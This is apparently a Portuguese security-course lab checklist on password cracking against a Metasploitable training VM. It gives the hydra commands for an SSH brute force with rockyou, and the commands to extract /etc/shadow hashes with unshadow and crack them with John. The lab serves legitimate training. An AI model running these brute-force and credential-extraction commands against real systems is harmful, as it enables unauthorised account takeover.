# Exercício 4 · Quebra de senha

**Objetivo:** descobrir uma senha de SSH por ataque online e quebrar um hash local por ataque offline.

**Precisa de:** Kali e Metasploitable. Teoria no capítulo Ataques a senhas. Libere a rockyou uma vez: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`.

> Só contra contas suas ou de treino. Testar senha alheia é crime.

## Parte A — online (hydra)

- [ ] Rodei `hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://<ip>`
- [ ] O hydra encontrou a senha
- [ ] Entrei com `ssh msfadmin@<ip>` para confirmar

## Parte B — offline (John)

- [ ] Criei um usuário de teste: `sudo useradd -m alvo && echo 'alvo:verao2024' | sudo chpasswd`
- [ ] Juntei os hashes: `sudo unshadow /etc/passwd /etc/shadow > hashes.txt`
- [ ] Quebrei com `john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt`
- [ ] Vi o resultado com `john --show hashes.txt`
- [ ] Apaguei o usuário de teste: `sudo userdel -r alvo`

## Pronto quando

Você achou uma senha pelos dois caminhos e entendeu a diferença: online depende da rede e deixa rastro; offline é rápido mas precisa do hash.

## Desafio extra

- [ ] Quebrei o mesmo hash com hashcat e comparei a velocidade
